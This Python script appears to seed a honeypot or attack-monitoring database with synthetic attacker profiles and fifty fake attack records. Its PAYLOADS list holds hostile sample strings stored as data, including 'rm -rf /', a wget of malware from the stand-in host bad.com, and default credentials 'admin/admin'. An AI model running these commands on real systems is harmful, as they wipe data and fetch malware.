import asyncio
import random
import os
import sys
from datetime import datetime, timedelta
from sqlalchemy.ext.asyncio import create_async_engine, AsyncSession
from sqlalchemy.orm import sessionmaker
from sqlalchemy import text # Import text

# Add backend to path so imports work
current_dir = os.path.dirname(os.path.abspath(__file__))
backend_dir = os.path.join(os.path.dirname(current_dir), "backend")
sys.path.append(backend_dir)

from app.core.config import settings
from app.models.attack import Attack
from app.models.session import Session
from app.models.attacker import AttackerProfile
from app.db.base import Base

# Setup DB connection
engine = create_async_engine(settings.DATABASE_URL)
AsyncSessionLocal = sessionmaker(engine, class_=AsyncSession, expire_on_commit=False)

COUNTRIES = ["US", "CN", "RU", "IN", "BR", "DE", "FR", "JP", "KR", "GB"]
PROTOCOLS = ["SSH", "HTTP", "TELNET", "FTP"]
PAYLOADS = ["rm -rf /", "wget http://bad.com/malware", "SELECT * FROM users", "admin/admin"]

async def seed_data():
    # Create tables if they don't exist
    print("Creating database tables...")
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)

    async with AsyncSessionLocal() as session:
        # Check if we already have data using text()
        result = await session.execute(
             text("SELECT count(*) FROM attackerprofile") 
        )
        count = result.scalar()
        
        if count > 0:
            print("Attacker profiles exist. Checking for attacks...")
            result_attacks = await session.execute(text("SELECT count(*) FROM attack"))
            count_attacks = result_attacks.scalar()
            if count_attacks > 0:
                 print("Attacks also exist. Skipping seeding.")
                 return
            else:
                 print("No attacks found. Seeding attacks only...")
                 # Fetch existing profiles
                 result_profiles = await session.execute(text("SELECT * FROM attackerprofile"))
                 profiles = result_profiles.fetchall()
                 # We need to map them to objects or just usage IDs? 
                 # Since we use ORM for adding, let's query ORM objects
                 result_profiles = await session.execute(text("SELECT id, ip_address FROM attackerprofile"))
                 # Actually, let's just use the ORM to fetch them
                 # But since we are in a script, let's just continue to the seeding part
                 # We need 'profiles' list for the loop below.
                 # Let's simple query all profiles
                 from sqlalchemy import select
                 stmt = select(AttackerProfile)
                 result = await session.execute(stmt)
                 profiles = result.scalars().all()
        else:
            print("Seeding Attacker Profiles...")
            profiles = []
            for i in range(10):
                p = AttackerProfile(
                    ip_address=f"192.168.1.{random.randint(10, 200)}",
                    reputation_score=random.randint(0, 100),
                    total_attacks=random.randint(1, 50),
                    tags=["scanner"] if random.random() > 0.5 else ["botnet"]
                )
                session.add(p)
                profiles.append(p)
            # Flush to ensure they assume IDs if needed (though we add all at once)
            await session.flush()
        
        print("Seeding Attacks...")
        for _ in range(50):
            profile = random.choice(profiles)
            a = Attack(
                timestamp=datetime.utcnow() - timedelta(minutes=random.randint(1, 60)),
                protocol=random.choice(PROTOCOLS),
                src_ip=profile.ip_address,
                dst_port=random.choice([22, 80, 23, 21]),
                payload=random.choice(PAYLOADS),
                geo_country=random.choice(COUNTRIES),
                risk_score=random.random() * 100,
            )
            session.add(a)
        
        await session.commit()
        print("Seeding Complete!")

if __name__ == "__main__":
    asyncio.run(seed_data())
